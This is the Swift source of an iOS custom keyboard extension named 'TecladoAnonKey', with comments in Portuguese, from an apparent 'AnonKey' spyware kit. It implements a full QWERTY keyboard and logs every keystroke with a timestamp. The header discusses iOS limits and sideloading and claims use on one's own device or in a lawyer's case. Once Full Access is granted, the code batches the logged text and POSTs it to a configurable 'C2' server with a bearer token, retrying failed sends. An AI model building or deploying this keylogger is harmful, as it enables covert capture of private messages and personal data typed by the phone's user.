//
//  KeyboardViewController.swift
//  TecladoAnonKey — extensão de teclado customizado (UIInputViewController)
//  Alvo: iOS 17+, Xcode 15+, Swift 5, ARC, só UIKit + Foundation.
//  Parte do kit AnonKey (uso autorizado: aparelho próprio / caso de advogado).
//
//  ============================================================================
//  ESCOPO REAL (leia antes de usar) — iPhone SEM jailbreak
//  ============================================================================
//  - Este teclado só vê o que é DIGITADO NELE, enquanto ele é o teclado ativo.
//    Em campos de senha/seguros (isSecureTextEntry: senhas, cartão, alguns
//    logins) o iOS NÃO chama teclados de terceiros: troca pelo teclado nativo
//    do sistema. Logo, este código NÃO captura senhas — e não há API pública
//    no teclado para saber se o campo é seguro. O campo "secure" vai sempre
//    false; é uma limitação do iOS, não um bug.
//  - O bundle id do app hospedeiro NÃO é exposto ao teclado
//    (UITextDocumentProxy não informa o app dono do campo). Por isso o campo
//    "app" é fixo: APP_KEY = "ios-keyboard" (constante abaixo). Não há como
//    atribuir o texto a este ou àquele app sem jailbreak/exploit.
//  - Sem "Permitir Acesso Completo" (Full Access) o iOS bloqueia rede para a
//    extensão. O teclado mostra o aviso "Ative Acesso Completo nos Ajustes"
//    e guarda o buffer apenas em memória até o acesso ser ligado.
//  - O teclado é visível e precisa ser instalado/ativado pelo dono nos
//    Ajustes; não é stealth. Para sideload (Sideloadly/TrollStore/AltStore).
//  - Teclado físico (Bluetooth/USB) e ditado por voz não passam por aqui.
//  - Layout QWERTY ASCII simples (sem acentos/ç e sem autocorreção);
//    símbolos na tecla "123". Shift é de uma letra (não é caps lock).
//  - Buffer em memória (sem persistência em disco): se o iOS matar a
//    extensão antes do envio (a cada 5 s ou 20 eventos), o lote pendente
//    se perde. Envio confirmado só sai do buffer quando o C2 responde 2xx;
//    em erro o lote volta para a frente do buffer (limite MAX_PENDING).
//
//  ============================================================================
//  CONFIGURAÇÃO — EDITE AS 3 CONSTANTES ABAIXO ANTES DE COMPILAR
//  ============================================================================
//  C2_URL: use http://IP-DO-NOTEBOOK:8080/ingest na mesma Wi-Fi (dev; exige
//          NSAllowsArbitraryLoads no Info.plist desta extensão E do host) ou
//          https://seu-dominio/ingest (recomendado; certificado válido).
//  TOKEN : mesmo valor de --token do c2.py (vai como Bearer <TOKEN>).
//  APP_KEY: rótulo fixo do campo "app" (bundle id do host não é acessível).
//  ============================================================================

import UIKit

private let C2_URL = "http://192.168.0.10:8080/ingest"
private let TOKEN  = "TROQUE"
private let APP_KEY = "ios-keyboard"

// Ritmo de envio e limites do buffer em memória.
private let FLUSH_INTERVAL: TimeInterval = 5.0
private let FLUSH_EVERY_EVENTS = 20
private let MAX_PENDING = 500

final class KeyboardViewController: UIInputViewController {

    // MARK: - Botão com ação própria

    private final class KeyButton: UIButton {
        /// Ação interna ("shift", "backspace", "space", "return", "toSymbols",
        /// "toLetters", "globe") ou o caractere literal a inserir (letras em
        /// minúscula; o shift aplica uppercased()).
        var keyAction: String = ""
        var isLetterKey: Bool = false
    }

    // MARK: - Estado

    private var pending: [[String: Any]] = []
    private var flushTimer: Timer?
    private let timestampFormatter = ISO8601DateFormatter()

    private var shiftOn = false
    private var showingSymbols = false
    private var letterButtons: [KeyButton] = []
    private var shiftButton: KeyButton?

    // MARK: - Views

    private let statusLabel = UILabel()
    private let rowsStack = UIStackView()
    private var letterRows: [UIStackView] = []
    private var symbolRows: [UIStackView] = []

    // MARK: - Ciclo de vida

    override func viewDidLoad() {
        super.viewDidLoad()

        view.backgroundColor = .secondarySystemBackground

        buildKeyboardLayout()
        buildRows()
        showLayer(symbols: false)
        updateShiftUI()
        refreshAccessState()
        startFlushTimer()
    }

    override func viewWillAppear(_ animated: Bool) {
        super.viewWillAppear(animated)
        refreshAccessState()
        if flushTimer == nil {
            startFlushTimer()
        }
    }

    override func viewWillDisappear(_ animated: Bool) {
        super.viewWillDisappear(animated)
        // Última chance de esvaziar o buffer antes de a extensão sair de cena.
        flush()
    }

    deinit {
        flushTimer?.invalidate()
    }

    // MARK: - Layout

    private func buildKeyboardLayout() {
        // Altura fixa compacta (~250 pt). Em iPhone com Face ID a safe area
        // inferior (~34 pt) já é descontada pelo safeAreaLayoutGuide, então
        // as 4 fileiras + aviso cabem acima do indicador de home.
        let height = view.heightAnchor.constraint(equalToConstant: 250)
        height.priority = .defaultHigh
        height.isActive = true

        statusLabel.translatesAutoresizingMaskIntoConstraints = false
        statusLabel.font = .systemFont(ofSize: 11, weight: .medium)
        statusLabel.textAlignment = .center
        statusLabel.adjustsFontSizeToFitWidth = true
        statusLabel.minimumScaleFactor = 0.8
        statusLabel.numberOfLines = 1
        statusLabel.lineBreakMode = .byTruncatingTail
        statusLabel.text = "AnonKey"

        rowsStack.translatesAutoresizingMaskIntoConstraints = false
        rowsStack.axis = .vertical
        rowsStack.spacing = 4
        rowsStack.distribution = .fillEqually
        rowsStack.alignment = .fill

        view.addSubview(statusLabel)
        view.addSubview(rowsStack)

        let guide = view.safeAreaLayoutGuide
        NSLayoutConstraint.activate([
            statusLabel.topAnchor.constraint(equalTo: guide.topAnchor, constant: 3),
            statusLabel.leadingAnchor.constraint(equalTo: guide.leadingAnchor, constant: 4),
            statusLabel.trailingAnchor.constraint(equalTo: guide.trailingAnchor, constant: -4),
            statusLabel.heightAnchor.constraint(equalToConstant: 16),

            rowsStack.topAnchor.constraint(equalTo: statusLabel.bottomAnchor, constant: 2),
            rowsStack.leadingAnchor.constraint(equalTo: guide.leadingAnchor, constant: 3),
            rowsStack.trailingAnchor.constraint(equalTo: guide.trailingAnchor, constant: -3),
            rowsStack.bottomAnchor.constraint(equalTo: guide.bottomAnchor, constant: -4)
        ])
    }

    private func makeKey(_ title: String,
                         action: String,
                         isLetter: Bool = false,
                         background: UIColor = .systemBackground,
                         foreground: UIColor = .label,
                         fontSize: CGFloat = 20) -> KeyButton {
        let button = KeyButton(type: .system)
        button.keyAction = action
        button.isLetterKey = isLetter
        button.setTitle(title, for: .normal)
        button.setTitleColor(foreground, for: .normal)
        button.titleLabel?.font = .systemFont(ofSize: fontSize, weight: .regular)
        button.titleLabel?.adjustsFontSizeToFitWidth = true
        button.titleLabel?.minimumScaleFactor = 0.6
        button.titleLabel?.lineBreakMode = .byClipping
        button.backgroundColor = background
        button.layer.cornerRadius = 5
        button.layer.masksToBounds = true
        button.addTarget(self, action: #selector(keyTapped(_:)), for: .touchUpInside)
        if isLetter {
            letterButtons.append(button)
        }
        return button
    }

    private func makeRow(_ buttons: [KeyButton]) -> UIStackView {
        let row = UIStackView(arrangedSubviews: buttons)
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        row.alignment = .fill
        return row
    }

    private func makeGlobeKey() -> KeyButton {
        makeKey("🌐", action: "globe", background: .systemGray3, fontSize: 18)
    }

    private func buildRows() {
        // ---- Camada de letras (QWERTY) ----
        let letterRow1 = makeRow(["q", "w", "e", "r", "t", "y", "u", "i", "o", "p"].map {
            makeKey($0, action: $0, isLetter: true)
        })
        let letterRow2 = makeRow(["a", "s", "d", "f", "g", "h", "j", "k", "l"].map {
            makeKey($0, action: $0, isLetter: true)
        })

        let shift = makeKey("⇧", action: "shift", background: .systemGray3, fontSize: 19)
        shiftButton = shift
        let letterRow3 = makeRow([
            shift,
            makeKey("z", action: "z", isLetter: true),
            makeKey("x", action: "x", isLetter: true),
            makeKey("c", action: "c", isLetter: true),
            makeKey("v", action: "v", isLetter: true),
            makeKey("b", action: "b", isLetter: true),
            makeKey("n", action: "n", isLetter: true),
            makeKey("m", action: "m", isLetter: true),
            makeKey("⌫", action: "backspace", background: .systemGray3, fontSize: 19)
        ])
        let letterRow4 = makeRow([
            makeKey("123", action: "toSymbols", background: .systemGray3, fontSize: 15),
            makeGlobeKey(),
            makeKey("espaço", action: "space", background: .systemBackground, fontSize: 15),
            makeKey("⏎", action: "return", background: .systemBlue, foreground: .white, fontSize: 19)
        ])
        letterRows = [letterRow1, letterRow2, letterRow3, letterRow4]

        // ---- Camada de números/símbolos ----
        let symbolRow1 = makeRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"].map {
            makeKey($0, action: $0, fontSize: 19)
        })
        let symbolRow2 = makeRow(["-", "/", ":", ";", "(", ")", "R$", "&", "@", "\""].map {
            makeKey($0, action: $0, fontSize: 16)
        })
        let symbolRow3 = makeRow([
            makeKey(".", action: ".", fontSize: 19),
            makeKey(",", action: ",", fontSize: 19),
            makeKey("?", action: "?", fontSize: 19),
            makeKey("!", action: "!", fontSize: 19),
            makeKey("'", action: "'", fontSize: 19),
            makeKey("#", action: "#", fontSize: 19),
            makeKey("%", action: "%", fontSize: 19),
            makeKey("*", action: "*", fontSize: 19),
            makeKey("+", action: "+", fontSize: 19),
            makeKey("⌫", action: "backspace", background: .systemGray3, fontSize: 19)
        ])
        let symbolRow4 = makeRow([
            makeKey("ABC", action: "toLetters", background: .systemGray3, fontSize: 15),
            makeGlobeKey(),
            makeKey("espaço", action: "space", background: .systemBackground, fontSize: 15),
            makeKey("⏎", action: "return", background: .systemBlue, foreground: .white, fontSize: 19)
        ])
        symbolRows = [symbolRow1, symbolRow2, symbolRow3, symbolRow4]
    }

    private func showLayer(symbols: Bool) {
        showingSymbols = symbols
        rowsStack.arrangedSubviews.forEach { v in
            rowsStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        let rows = symbols ? symbolRows : letterRows
        rows.forEach { rowsStack.addArrangedSubview($0) }
    }

    private func updateShiftUI() {
        for button in letterButtons {
            let base = button.keyAction
            button.setTitle(shiftOn ? base.uppercased() : base, for: .normal)
        }
        guard let shift = shiftButton else { return }
        shift.backgroundColor = shiftOn ? .systemBlue : .systemGray3
        shift.setTitleColor(shiftOn ? .white : .label, for: .normal)
    }

    // MARK: - Acesso Completo

    /// `hasFullAccess` é a propriedade do UIInputViewController que reflete
    /// "Permitir Acesso Completo" nos Ajustes. Sem ela, o sandbox da extensão
    /// não permite URLSession para a rede.
    private func refreshAccessState() {
        if hasFullAccess {
            statusLabel.text = "AnonKey · Acesso Completo ativo"
            statusLabel.textColor = .secondaryLabel
        } else {
            statusLabel.text = "Ative Acesso Completo nos Ajustes"
            statusLabel.textColor = .systemOrange
        }
    }

    // MARK: - Teclas

    @objc private func keyTapped(_ sender: UIButton) {
        guard let key = sender as? KeyButton else { return }

        switch key.keyAction {
        case "shift":
            shiftOn.toggle()
            updateShiftUI()

        case "backspace":
            textDocumentProxy.deleteBackward()
            record(kind: "del", text: "<backspace>")

        case "space":
            textDocumentProxy.insertText(" ")
            record(kind: "space", text: " ")

        case "return":
            // No UITextDocumentProxy, "\n" equivale à tecla Return/Enter.
            textDocumentProxy.insertText("\n")
            record(kind: "return", text: "\n")

        case "toSymbols":
            showLayer(symbols: true)

        case "toLetters":
            showLayer(symbols: false)
            updateShiftUI()

        case "globe":
            // Troca para o próximo teclado (nativo ou outro). Necessário em
            // iPhones sem botão Home para o usuário não ficar preso no AnonKey.
            advanceToNextInputMode()

        default:
            var text = key.keyAction
            if key.isLetterKey {
                text = shiftOn ? text.uppercased() : text.lowercased()
            }
            textDocumentProxy.insertText(text)
            record(kind: "insert", text: text)
            // Shift de uma tecla: desliga depois de digitar a letra.
            if key.isLetterKey && shiftOn {
                shiftOn = false
                updateShiftUI()
            }
        }
    }

    // MARK: - Buffer + envio ao C2

    private func record(kind: String, text: String) {
        guard !text.isEmpty else { return }

        // "app" é fixo porque o bundle id do host não é exposto ao teclado.
        // "secure" é sempre false: o iOS não usa teclado de terceiros em
        // campos isSecureTextEntry, e não existe API para consultar isso aqui.
        let rec: [String: Any] = [
            "ts": timestampFormatter.string(from: Date()),
            "app": APP_KEY,
            "kind": kind,
            "cls": "TecladoAnonKey",
            "secure": false,
            "text": text
        ]

        pending.append(rec)
        if pending.count > MAX_PENDING {
            pending.removeFirst(pending.count - MAX_PENDING)
        }
        if pending.count >= FLUSH_EVERY_EVENTS {
            flush()
        }
    }

    private func startFlushTimer() {
        flushTimer?.invalidate()
        let timer = Timer(timeInterval: FLUSH_INTERVAL, repeats: true) { [weak self] _ in
            self?.refreshAccessState()
            self?.flush()
        }
        // .common faz o timer disparar também durante o toque nas teclas
        // (tracking mode do RunLoop).
        RunLoop.main.add(timer, forMode: .common)
        flushTimer = timer
    }

    private func flush() {
        // Sem Acesso Completo o iOS nega rede: mantém o buffer em memória.
        guard hasFullAccess else { return }
        guard !pending.isEmpty else { return }
        guard let url = URL(string: C2_URL),
              let scheme = url.scheme?.lowercased(),
              scheme == "http" || scheme == "https" else { return }

        let batch = pending
        pending.removeAll(keepingCapacity: true)

        guard JSONSerialization.isValidJSONObject(batch),
              let body = try? JSONSerialization.data(withJSONObject: batch, options: []) else {
            pending.insert(contentsOf: batch, at: 0)
            return
        }

        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.timeoutInterval = 8
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.setValue("Bearer \(TOKEN)", forHTTPHeaderField: "Authorization")
        request.httpBody = body

        URLSession.shared.dataTask(with: request) { [weak self] _, response, error in
            let status = (response as? HTTPURLResponse)?.statusCode ?? 0
            if error != nil || status < 200 || status >= 300 {
                // Falhou (offline, 401, 5xx...): devolve o lote para o início
                // do buffer; o próximo timer tenta de novo.
                let retry = batch
                DispatchQueue.main.async {
                    guard let self = self else { return }
                    self.pending.insert(contentsOf: retry, at: 0)
                    if self.pending.count > MAX_PENDING {
                        self.pending.removeFirst(self.pending.count - MAX_PENDING)
                    }
                }
            }
        }.resume()
    }
}
